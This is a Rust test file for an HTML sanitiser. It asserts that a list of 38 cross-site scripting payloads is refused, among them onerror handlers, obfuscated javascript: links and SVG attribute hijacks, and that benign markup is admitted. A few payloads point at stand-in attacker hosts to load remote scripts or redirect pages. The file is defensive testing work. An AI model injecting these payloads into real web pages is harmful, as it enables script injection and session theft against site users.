use super::markup::check_markup;
use kxed_livecell::elements::{HtmlButton, HtmlDiv, HtmlStyle, ToHtml};
use kxed_livecell::Html;

const ATTACKS: [&str; 38] = [
    "<div x-html=\"body\"></div>",
    "</a x='<b title=\"'><img src=x onerror=alert(1)>\">",
    "</ <b title=\"> <img src=x onerror=alert(1)>\">",
    "<p>x</p></>",
    "<a :href=\"'javascript:alert(1)'\">x</a>",
    "<img x-bind:onerror.camel=\"handler\" src=x>",
    "<div x-bind=\"spread\"></div>",
    "<div v-bind=\"spread\"></div>",
    "<img src=x onerror=alert(1)>",
    "<img/onerror=alert(1) src=x>",
    "<p>x</p><ScRiPt>alert(1)</ScRiPt>",
    "<script\x0c>alert(1)</script>",
    "<svg OnLoad=alert(1)></svg>",
    "<a href=\"javascript:alert(1)\">x</a>",
    "<a href=\"  java\tscript:alert(1)\">x</a>",
    "<a href=\"&#106;avascript:alert(1)\">x</a>",
    "<a href=\"javascript&colon;alert(1)\">x</a>",
    "<a href=VBScript:msgbox(1)>x</a>",
    "<svg><a xlink:href=\"javascript:alert(1)\">x</a></svg>",
    "<form action=\"javascript:alert(1)\"></form>",
    "<button formaction='javascript:alert(1)'>x</button>",
    "<iframe srcdoc=\"&lt;script&gt;alert(1)&lt;/script&gt;\"></iframe>",
    "<div srcdoc=\"x\"></div>",
    "<base href=\"https://attacker.example.test/\">",
    "<meta http-equiv=\"refresh\" content=\"0;url=https://attacker.example.test\">",
    "<!--><img src=x onerror=alert(1)>-->",
    "<svg><style><img src=x onerror=alert(1)></style></svg>",
    "<textarea><a title=\"</textarea><img src=x onerror=alert(1)>\"></a></textarea>",
    "<svg><set attributeName=\"href\" to=\"javascript:alert(1)\"/></svg>",
    "<svg><animate attributeName=\"xlink:href\" values=\"javascript:alert(1)\"/></svg>",
    "<svg><set attributeName=\"src\" to=\"https://evil.example/x.js\"/></svg>",
    "<svg><set attributeName=\"action\" to=\"https://evil.example\"/></svg>",
    "<svg><set attributeName=\"formaction\" to=\"https://evil.example\"/></svg>",
    "<svg><set attributeName=\"form\" to=\" hijacked \"/></svg>",
    "<svg><set :attributeName=\"target\" to=\"javascript:alert(1)\"/></svg>",
    "<svg><set x-bind:attributeName=\"target\" to=\"javascript:alert(1)\"/></svg>",
    "<svg><set v-bind:attributeName=\"target\" to=\"javascript:alert(1)\"/></svg>",
    "<p>ok</p><img src=\"x\"",
];

#[test]
fn executable_or_ambiguous_markup_is_refused() {
    for attack in ATTACKS {
        assert!(check_markup(attack).is_err(), "{attack:?}");
    }
    assert!(check_markup("<p>a\0b</p>").is_err());
}

#[test]
fn typed_html_with_alpine_directives_and_inert_markup_is_admitted() {
    let html = HtmlDiv::new()
        .attr("x-data", "kxedNotification({ms: 5000})")
        .attr("x-on:mouseenter", "stop()")
        .attr("@keydown.escape", "close()")
        .attr(":class", "{open: open}")
        .attr("x-bind:aria-expanded", "open ? 'true' : 'false'")
        .data("livecell-click", "$notifications.read")
        .data("livecell-params", "[{\"id\":\"a<b>&c\"}]")
        .child(
            HtmlStyle::new()
                .child(Html::dangerously_from_raw(".a > .b { color: red }"))
                .to_html(),
        )
        .child(Html::dangerously_from_raw(
            "<svg viewBox='0 0 24 24'><use href=\"#icon\"/><animate attributeName=\"opacity\" values=\"0;1\"/></svg>",
        ))
        .child(Html::text("1 < 2 and <script> as text"))
        .child(
            HtmlButton::new()
                .r#type("button")
                .attr("x-on:click.prevent", "open = !open")
                .child(Html::text("Open"))
                .to_html(),
        )
        .to_html()
        .into_string();
    assert_eq!(check_markup(&html), Ok(()), "{html}");
    for link in [
        "<a href=\"/orders?id=1&amp;tab=2\">x</a>",
        "<a href=\"https://example.test/a:b\">x</a>",
        "<a href=\"mailto:ops@example.test\">x</a>",
        "<img src=\"data:image/png;base64,AAAA\" alt=\"\">",
        "<a href=\"#section\">x</a>",
    ] {
        assert_eq!(check_markup(link), Ok(()), "{link}");
    }
}
